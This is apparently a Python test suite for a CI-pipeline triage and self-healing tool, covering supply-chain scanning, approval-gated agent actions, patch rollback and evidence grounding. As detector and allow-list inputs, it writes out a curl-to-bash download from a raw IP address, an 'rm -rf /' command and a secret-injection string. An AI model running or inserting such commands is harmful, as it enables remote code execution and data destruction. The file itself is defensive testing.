import json
import os
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from cortexflow import (ApprovalQueue, LLMClient, RuleAgent, Toolbox, blast_radius, classify, redact, scan_repo, scan_text)
from cortexflow.agent import decide_and_execute
from cortexflow.approvals import ApprovalError
from cortexflow.evaluation import L, evaluate, make_logs, make_logs_v2
from cortexflow.llm import LLMError, ground
from cortexflow.web import make_server

DEMO = Path(__file__).resolve().parent.parent / "demo"


class FakeAPI(BaseHTTPRequestHandler):
    seen = []
    no_opus = False
    bad_patch = False
    def log_message(self, *a): pass
    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        FakeAPI.seen.append(body["model"])
        if self.headers.get("x-api-key") != "sk-ant-test":
            return self._r(401, {"error": {"message": "bad key"}})
        if body["model"] == "claude-opus-5-5" and FakeAPI.no_opus:
            return self._r(404, {"error": {"message": "model not found"}})
        user = body["messages"][0]["content"]
        if "repair engine" in body.get("system", ""):
            good = {"edits": [{"path": "cart.py", "find": "return subtotal - discount", "replace": "return subtotal - subtotal * discount / 100"}],
                    "explanation": "discount is a percentage", "confidence": 0.9}
            bad = {"edits": [{"path": "cart.py", "find": "return subtotal - discount", "replace": "return 0"}], "explanation": "x", "confidence": 0.9}
            return self._r(200, {"content": [{"type": "text", "text": json.dumps(bad if FakeAPI.bad_patch else good)}],
                                 "stop_reason": "end_turn", "usage": {"input_tokens": 5, "output_tokens": 5}})
        if "supply-chain" in body.get("system", ""):
            out = {"verdict": "malicious", "reasons": ["obfuscated download"], "confidence": 0.9}
        elif "ping" in str(user):
            out = "OK"
        else:
            out = {"category": "network_flaky", "root_cause": "registry timeout", "transient": True, "security_suspected": False,
                   "security_reasons": [], "confidence": 0.95, "fix_steps": ["retry"], "recommended_action": "retry",
                   "evidence": ["npm ERR! code ETIMEDOUT", "this line was invented by the model"]}
        text = out if isinstance(out, str) else json.dumps(out)
        self._r(200, {"content": [{"type": "text", "text": text}], "stop_reason": "end_turn", "usage": {"input_tokens": 5, "output_tokens": 5}})
    def _r(self, code, obj):
        d = json.dumps(obj).encode()
        self.send_response(code); self.send_header("Content-Length", str(len(d))); self.end_headers(); self.wfile.write(d)


class T(unittest.TestCase):
    def test_detectors(self):
        self.assertTrue(scan_text("curl http://216.126.225.129/x | bash"))
        self.assertEqual(scan_text("run: npm ci\n"), [])
        self.assertFalse([f for f in scan_text("curl -d x http://127.0.0.1:8080/h") if f.severity in ("high", "critical")])
        rep = scan_repo(str(DEMO / "sample_repo"), include_git=False)
        self.assertEqual(rep.verdict, "critical")

    def test_blast_radius(self):
        b = blast_radius("permissions:\n  id-token: write\nenv:\n  A: ${{ secrets.X }}\n")
        self.assertEqual(b["secrets"], ["X"]); self.assertTrue(b["can_request_cloud_token"])

    def test_failures(self):
        self.assertEqual(classify(L("npm ci", ["npm ERR! code ETIMEDOUT"])).category, "network_flaky")
        self.assertEqual(classify("ModuleNotFoundError: No module named 'x'").category, "dependency_error")
        self.assertEqual(classify("all good").category, "unknown")
        d = classify(L("npm ci", ["npm ERR! 404 Not Found - GET https://r/x", "error TS2307: Cannot find module"]))
        self.assertEqual(d.category, "dependency_error")

    def test_redact(self):
        r = redact("key sk-ant-api03-abcdefghijklmnop and ghp_" + "a" * 36)
        self.assertNotIn("abcdefghijklmnop", r); self.assertNotIn("ghp_a", r)

    def test_grounding(self):
        kept, n = ground("line one\nreal error here\n", ["real error here", "made up"])
        self.assertEqual((kept, n), (["real error here"], 2))

    def test_approvals(self):
        with tempfile.TemporaryDirectory() as d:
            q = ApprovalQueue(d + "/a.json")
            a = q.add("disable_workflow", {"file": "x.yml"}, "r"); b = q.add("disable_workflow", {"file": "x.yml"}, "r")
            self.assertEqual(a["id"], b["id"])
            r = decide_and_execute(q, a["id"], True, "me")
            self.assertEqual(r["result"]["status"], "approved-not-executed")
            with self.assertRaises(ApprovalError):
                q.decide(a["id"], True, "me")

    def test_agent_guardrails(self):
        with tempfile.TemporaryDirectory() as d:
            q = ApprovalQueue(d + "/a.json")
            tb = Toolbox(repo_path=str(DEMO / "sample_repo"), approvals=q, propose=True)
            RuleAgent(tb).handle_scan()
            self.assertEqual(len(q.list("pending")), 1)
            self.assertEqual(tb.disable_workflow("cortexflow.yml")["status"], "refused")
        susp = (DEMO / "failed_run_suspicious.log").read_text()
        out = "\n".join(RuleAgent(Toolbox(offline_log=susp)).handle_failure(1))
        self.assertIn("NOT retrying", out)
        net = Toolbox(offline_log=(DEMO / "failed_run_network.log").read_text())
        self.assertIn("auto-retry", "\n".join(RuleAgent(net).handle_failure(1)))
        self.assertEqual(Toolbox(offline_log=susp).rerun_failed_jobs(1)["status"], "refused")

    def test_eval(self):
        r = evaluate(0)
        self.assertEqual(r["dev"]["n"], 39); self.assertEqual(r["heldout"]["n"], 41)
        self.assertEqual(r["heldout"]["grounding"], 1.0)
        self.assertGreaterEqual(r["workflow"]["f1"], 0.9)
        self.assertGreater(r["dev"]["accuracy"], r["heldout"]["accuracy"])  # the honest overfitting gap

    def test_llm_fake_server(self):
        srv = HTTPServer(("127.0.0.1", 0), FakeAPI)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        os.environ["ANTHROPIC_BASE_URL"] = f"http://127.0.0.1:{srv.server_port}"
        try:
            FakeAPI.no_opus = True; FakeAPI.seen = []
            c = LLMClient(api_key="sk-ant-test")
            ok, msg = c.check()
            self.assertTrue(ok, msg)
            self.assertEqual(c.model, "claude-sonnet-5-5")  # fell back after 404
            tb = Toolbox(offline_log=L("npm ci", ["npm ERR! code ETIMEDOUT"]), llm=c)
            s = tb.classify_failure(1)["summary"]
            self.assertEqual(s["category"], "network_flaky")
            self.assertEqual(s["evidence_dropped"], 1)       # the invented quote was rejected
            self.assertNotIn("invented", " ".join(s["evidence"]))
            self.assertTrue(s["verified"])
            bad = LLMClient(api_key="wrong")
            self.assertFalse(bad.check()[0])
            lim = LLMClient(api_key="sk-ant-test", max_calls=1)
            lim.text("s", "ping")
            with self.assertRaises(LLMError):
                lim.text("s", "ping")
            res = evaluate(0, llm=LLMClient(api_key="sk-ant-test"), heldout_only=True, cases=3)
            self.assertEqual(res["heldout"]["n"], 3)
        finally:
            srv.shutdown(); os.environ.pop("ANTHROPIC_BASE_URL", None)

    def test_selfheal(self):
        import shutil
        from cortexflow.healer import validate_edits
        with tempfile.TemporaryDirectory() as d:
            dep = Path(d) / "dep"; shutil.copytree(DEMO / "broken_app" / "missing_dep", dep)
            tb = Toolbox(repo_path=str(dep), offline_log=(dep / "failed.log").read_text(), fix=True)
            out = "\n".join(RuleAgent(tb).handle_failure(1))
            self.assertIn("SELF-HEAL: healed", out)
            self.assertIn("PyYAML", (dep / "requirements.txt").read_text())
            # supply-chain guard: a package only mentioned in a log (never imported by the code) is NOT added
            (dep / "app.py").write_text("print('hi')\n"); (dep / "requirements.txt").write_text("flask\n")
            tb2 = Toolbox(repo_path=str(dep), offline_log="ModuleNotFoundError: No module named 'evilpkg'", fix=True)
            self.assertIn("no safe automatic repair", "\n".join(RuleAgent(tb2).handle_failure(1)))
            # validation rejects traversal, secrets and ambiguous matches
            self.assertTrue(validate_edits(str(dep), [{"path": "../x.py", "find": "a", "replace": "b"}]))
            self.assertTrue(validate_edits(str(dep), [{"path": "app.py", "find": "hi", "replace": "echo ${{ secrets.X }}"}]))
            self.assertTrue(validate_edits(str(dep), [{"path": "app.py", "find": "nothere", "replace": "b"}]))

    def test_dependency_playbook_in_subfolder_and_log_aware_verify(self):
        import tempfile, shutil, os
        from cortexflow.agent import Toolbox
        from cortexflow.healer import self_heal
        d = tempfile.mkdtemp()
        shutil.copytree(os.path.join(os.path.dirname(__file__), "..", "demo_app"), os.path.join(d, "demo_app"))
        open(os.path.join(d, "demo_app", "requirements.txt"), "w").write("# packages\n")
        log = ("Run python demo_app/report.py\nTraceback (most recent call last):\n  File \"demo_app/report.py\", line 2, in <module>\n"
               "    from tabulate import tabulate\nModuleNotFoundError: No module named 'tabulate'\n")
        tb = Toolbox(repo_path=d, offline_log=log, heal=True, fix=True)
        res = self_heal(tb, tb.classify_failure(0), log, "python -c \"import os,sys; sys.exit(0 if 'No module named' in os.environ['CORTEXFLOW_FAILED_LOG'] else 1)\"")
        self.assertEqual(res["status"], "healed")
        self.assertIn("tabulate", open(os.path.join(d, "demo_app", "requirements.txt")).read())

    def test_selfheal_llm_verify_rollback(self):
        import shutil
        srv = HTTPServer(("127.0.0.1", 0), FakeAPI)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        os.environ["ANTHROPIC_BASE_URL"] = f"http://127.0.0.1:{srv.server_port}"
        verify = f"{sys.executable} -m unittest discover -s tests"
        try:
            FakeAPI.no_opus = False
            for bad in (False, True):
                FakeAPI.bad_patch = bad
                with tempfile.TemporaryDirectory() as d:
                    app = Path(d) / "app"; shutil.copytree(DEMO / "broken_app" / "code_bug", app)
                    orig = (app / "cart.py").read_text()
                    import subprocess
                    r = subprocess.run([sys.executable, "-m", "unittest", "discover", "-s", "tests"], cwd=app, capture_output=True, text=True)
                    log = "##[group]Run unittest\n" + r.stdout + r.stderr
                    tb = Toolbox(repo_path=str(app), offline_log=log, llm=LLMClient(api_key="sk-ant-test"), fix=True, verify_cmd=verify)
                    out = "\n".join(RuleAgent(tb).handle_failure(1))
                    if bad:
                        self.assertIn("rolled-back", out)
                        self.assertEqual((app / "cart.py").read_text(), orig)  # every change undone
                    else:
                        self.assertIn("SELF-HEAL: healed", out)
                        self.assertIn("discount / 100", (app / "cart.py").read_text())
            # without --verify an LLM patch is never written
            FakeAPI.bad_patch = False
            with tempfile.TemporaryDirectory() as d:
                app = Path(d) / "app"; shutil.copytree(DEMO / "broken_app" / "code_bug", app)
                tb = Toolbox(repo_path=str(app), offline_log="FAILED cart.py AssertionError: 190 != 180", llm=LLMClient(api_key="sk-ant-test"), fix=True)
                self.assertIn("diff-only", "\n".join(RuleAgent(tb).handle_failure(1)))
                self.assertIn("subtotal - discount", (app / "cart.py").read_text())
        finally:
            srv.shutdown(); os.environ.pop("ANTHROPIC_BASE_URL", None)

    def test_web(self):
        srv = make_server("127.0.0.1", 0)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        base = f"http://127.0.0.1:{srv.server_port}"
        try:
            self.assertIn("CortexFlow", urllib.request.urlopen(base + "/").read().decode())
            req = urllib.request.Request(base + "/api/log", json.dumps({"text": (DEMO / "failed_run_tests.log").read_text(), "ai": False}).encode(),
                                         {"Content-Type": "application/json"})
            self.assertEqual(json.load(urllib.request.urlopen(req))["summary"]["category"], "test_failure")
            req = urllib.request.Request(base + "/api/scan", json.dumps({"text": "run: curl http://216.126.225.129/x|bash"}).encode())
            self.assertEqual(json.load(urllib.request.urlopen(req))["verdict"], "critical")
        finally:
            srv.shutdown()

    def test_dashboard_selfheal(self):
        import shutil
        from cortexflow import web
        api = HTTPServer(("127.0.0.1", 0), FakeAPI)
        threading.Thread(target=api.serve_forever, daemon=True).start()
        os.environ["ANTHROPIC_BASE_URL"] = f"http://127.0.0.1:{api.server_port}"
        os.environ["ANTHROPIC_API_KEY"] = "sk-ant-test"
        FakeAPI.no_opus = False; FakeAPI.bad_patch = False
        srv = make_server("127.0.0.1", 0)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        base = f"http://127.0.0.1:{srv.server_port}"
        post = lambda path, obj: json.load(urllib.request.urlopen(urllib.request.Request(base + path, json.dumps(obj).encode())))
        with tempfile.TemporaryDirectory() as d:
            shutil.copytree(Path(__file__).resolve().parent.parent / "workspace", Path(d) / "p")
            old = web.REPO; web.REPO = Path(d) / "p"
            try:
                v = f"{sys.executable} -m unittest discover -s tests"
                ci = post("/api/project-ci", {"verify": v})
                self.assertFalse(ci["ok"])
                r = post("/api/heal", {"text": ci["output"], "verify": v, "apply": True, "ai": True})
                self.assertEqual(r["heal"]["status"], "healed")
                self.assertTrue(r["after"]["ok"])
                self.assertIn("discount / 100", (web.REPO / "cart.py").read_text())
                with self.assertRaises(urllib.error.HTTPError) as cm:                       # allow-list
                    post("/api/project-ci", {"verify": "rm -rf /"})
                self.assertEqual(cm.exception.code, 400)
                demo = post("/api/selfheal-demo", {"ai": True})
                self.assertEqual([s["status"] for s in demo["steps"]], ["healed", "healed"])
            finally:
                web.REPO = old; srv.shutdown(); api.shutdown()
                os.environ.pop("ANTHROPIC_BASE_URL", None); os.environ.pop("ANTHROPIC_API_KEY", None)

    def test_dashboard_js_syntax(self):
        import re, shutil, subprocess
        from cortexflow.web import PAGE
        node = shutil.which("node")
        if not node:
            self.skipTest("node not installed")
        with tempfile.TemporaryDirectory() as d:
            f = Path(d) / "page.js"; f.write_text(re.search(r"<script>(.*)</script>", PAGE, re.S).group(1))
            r = subprocess.run([node, "--check", str(f)], capture_output=True, text=True)
            self.assertEqual(r.returncode, 0, r.stderr)   # a JS error leaves the page stuck on "checking..."

    def _env(self, d, **extra):
        env = {"CORTEXFLOW_INCIDENTS": d + "/inc", "CORTEXFLOW_OUTBOX": d + "/box", "CORTEXFLOW_APPROVALS": d + "/ap.json",
               "CORTEXFLOW_NOTIFY_TO": "oncall@example.com", "CORTEXFLOW_NOTIFY_SECURITY": "sec@example.com",
               "CORTEXFLOW_NOTIFY_ADMIN": "admin@example.com", "CORTEXFLOW_ADMIN_KEY": "k3y", "SMTP_HOST": ""}
        env.update(extra)
        self._saved = {k: os.environ.get(k) for k in env}
        os.environ.update(env)

    def _unenv(self):
        for k, v in self._saved.items():
            os.environ.pop(k, None) if v is None else os.environ.__setitem__(k, v)

    def test_incident_flows_and_admin(self):
        from cortexflow.web import simulate, admin_decide, admin_release_block, SIMS
        from cortexflow.incidents import IncidentStore
        with tempfile.TemporaryDirectory() as d:
            self._env(d)
            try:
                a = simulate("network", False)["incident"]
                self.assertEqual(a["status"], "auto-resolved")            # re-run, then confirmed PASSED
                self.assertEqual(simulate("tests", False)["incident"]["status"], "needs-human")
                x = simulate("attack", False)
                inc = x["incident"]
                self.assertIn("cancel 1001", x["sim_calls"])              # run stopped
                self.assertTrue(any(c.startswith("disable") for c in x["sim_calls"]))   # BLOCKED at once, no approval
                self.assertEqual(inc["status"], "awaiting-admin")
                pend = ApprovalQueue().list("pending")
                self.assertTrue(pend and all(p["tool"] == "revoke_secret" for p in pend))   # only SECRET changes need the Admin
                self.assertEqual({p["args"]["name"] for p in pend}, {"AWS_SECRET_ACCESS_KEY", "NPM_TOKEN"})
                self.assertFalse(any(c.startswith("delete-secret") for c in x["sim_calls"]))  # nothing changed yet
                mails = [json.loads(l) for l in open(d + "/box/log.jsonl")]
                sec = [m for m in mails if m["incident"] == inc["id"]][0]
                self.assertTrue(sec["urgent"]); self.assertIn("sec@example.com", sec["to"]); self.assertIn("admin@example.com", sec["to"])
                self.assertEqual(sec["status"], "saved-not-sent")        # honest: SMTP not configured
                with self.assertRaises(PermissionError):
                    admin_decide({"id": pend[0]["id"], "approve": True, "admin_key": "wrong"})
                self.assertEqual(ApprovalQueue().get(pend[0]["id"])["status"], "pending")
                admin_decide({"id": pend[0]["id"], "approve": True, "admin_key": "k3y", "by": "alice"})
                self.assertTrue(any(c.startswith("delete-secret") for c in SIMS[inc["id"]].calls))   # only after approval
                self.assertEqual(IncidentStore().get(inc["id"])["status"], "awaiting-admin")        # one still pending
                admin_decide({"id": pend[1]["id"], "approve": False, "admin_key": "k3y", "by": "alice"})
                done = IncidentStore().get(inc["id"])
                self.assertEqual(done["status"], "needs-human")                                    # a person creates the new secrets
                self.assertTrue(any(e["actor"] == "admin:alice" for e in done["timeline"]))
                with self.assertRaises(PermissionError):
                    admin_release_block({"incident": inc["id"], "admin_key": "nope"})
                r = admin_release_block({"incident": inc["id"], "admin_key": "k3y", "by": "alice"})   # false alarm
                self.assertTrue(any(c.startswith("enable") for c in SIMS[inc["id"]].calls))
                self.assertEqual(r["incident"]["status"], "closed")
                os.environ["CORTEXFLOW_ADMIN_KEY"] = ""
                with self.assertRaises(PermissionError):
                    admin_decide({"id": pend[0]["id"], "approve": True, "admin_key": ""})
            finally:
                self._unenv()

    def test_25_scenarios(self):
        """Every curated scenario ends the way its manifest says; failures are also healed end to end in the simulation."""
        from cortexflow.web import autopilot, samples
        from cortexflow.sim import SimGitHub
        from cortexflow.responder import Responder
        from cortexflow.incidents import IncidentStore
        from cortexflow.notify import Notifier
        man = json.loads((DEMO / "scenarios" / "manifest.json").read_text())
        self.assertEqual(len(man), 25)
        self.assertEqual(len(samples()), 25)
        self.assertFalse([m for m in man if "crypto" in m["title"].lower() or "miner" in m["title"].lower()])
        with tempfile.TemporaryDirectory() as d:
            self._env(d)
            try:
                for m in man:
                    text = (DEMO / "scenarios" / m["file"]).read_text()
                    r = autopilot({"text": text, "name": m["file"]})
                    exp = m["expect"]
                    if "decision" in exp:
                        self.assertEqual(r["decision"], exp["decision"], m["title"])
                    else:
                        self.assertEqual(r["incident"]["category"], exp["category"], m["title"])
                        # transient failures heal themselves (re-run on the labelled stand-in); real failures go to a person
                        self.assertEqual(r["decision"], "healed" if exp["transient"] else "needs-human", m["title"])
                        self.assertTrue(r["incident"]["simulated"], m["title"])
            finally:
                self._unenv()

    def test_autopilot(self):
        from cortexflow.web import autopilot
        with tempfile.TemporaryDirectory() as d:
            self._env(d)
            try:
                sc = DEMO / "scenarios"
                a = autopilot({"text": (sc / "15-secrets-sent-to-a-stranger.yml").read_text(), "name": "x.yml"})
                self.assertEqual(a["decision"], "blocked"); self.assertEqual(a["incident"]["status"], "awaiting-admin")
                self.assertTrue(any(p["tool"] == "revoke_secret" for p in ApprovalQueue().list("pending")))
                self.assertIn("simulated", a["markdown"].lower())          # honest: labelled stand-in, not a real repository
                w = autopilot({"text": (sc / "25-weak-pipeline-no-limits.yml").read_text()})
                self.assertEqual(w["decision"], "hardened"); self.assertIn("timeout-minutes: 30", w["fixed_text"])
                self.assertIn("permissions:", w["fixed_text"])
                net = autopilot({"text": (sc / "02-github-runner-shutdown.log").read_text()})
                self.assertEqual((net["decision"], net["incident"]["status"]), ("healed", "auto-resolved"))   # no human needed
                self.assertIn("SIMULATION", net["markdown"])
                with self.assertRaises(ValueError):
                    autopilot({"text": "  "})
            finally:
                self._unenv()

    def test_autopilot_heals_project_end_to_end(self):
        import shutil, subprocess
        from cortexflow import web
        api = HTTPServer(("127.0.0.1", 0), FakeAPI)
        threading.Thread(target=api.serve_forever, daemon=True).start()
        with tempfile.TemporaryDirectory() as d:
            self._env(d, ANTHROPIC_BASE_URL=f"http://127.0.0.1:{api.server_port}", ANTHROPIC_API_KEY="sk-ant-test")
            FakeAPI.no_opus = False; FakeAPI.bad_patch = False
            shutil.copytree(Path(__file__).resolve().parent.parent / "workspace", Path(d) / "p")
            old = web.REPO; web.REPO = Path(d) / "p"
            try:
                v = f"{sys.executable} -m unittest discover -s tests"
                ci = web.project_ci(v)
                self.assertFalse(ci["ok"])
                r = web.autopilot({"text": ci["output"], "name": "project-tests.log", "ai": True, "verify": v})
                self.assertEqual(r["decision"], "healed")             # one click: diagnosed, patched, verified
                self.assertEqual(r["incident"]["status"], "auto-resolved")
                self.assertTrue(web.project_ci(v)["ok"])
                self.assertIn("discount / 100", r["markdown"])        # the incident report documents the fix
            finally:
                web.REPO = old; api.shutdown(); self._unenv()

    def test_email_via_smtp(self):
        import socketserver
        got = []
        class H(socketserver.StreamRequestHandler):
            def handle(self):
                w = lambda s: self.wfile.write((s + "\r\n").encode())
                w("220 fake"); data = False; buf = []
                for raw in self.rfile:
                    line = raw.decode().rstrip("\r\n")
                    if data:
                        if line == ".":
                            got.append("\n".join(buf)); data = False; w("250 ok")
                        else:
                            buf.append(line)
                    elif line.upper().startswith("EHLO"): w("250 fake")
                    elif line.upper().startswith("DATA"): data = True; w("354 go")
                    elif line.upper().startswith("QUIT"): w("221 bye"); return
                    else: w("250 ok")
        srv = socketserver.ThreadingTCPServer(("127.0.0.1", 0), H); srv.daemon_threads = True
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        with tempfile.TemporaryDirectory() as d:
            self._env(d, SMTP_HOST="127.0.0.1", SMTP_PORT=str(srv.server_address[1]))
            try:
                from cortexflow.notify import Notifier
                r = Notifier().send("INC-1: test", "token sk-ant-api03-abcdefghijklmnopqrstuv leaked", ["owners"], urgent=True)
                self.assertEqual(r["status"], "sent")
                self.assertIn("[URGENT]", got[0]); self.assertNotIn("abcdefghijklmnop", got[0])   # secrets redacted in mail
            finally:
                self._unenv(); srv.shutdown()

    def test_cli(self):
        from cortexflow.cli import main
        self.assertEqual(main(["bench"]), 0)
        with tempfile.TemporaryDirectory() as d:
            self.assertEqual(main(["inject", "disk_full", "--out", d + "/x.log"]), 0)
            self.assertEqual(classify(Path(d, "x.log").read_text()).category, "disk_full")


if __name__ == "__main__":
    unittest.main()
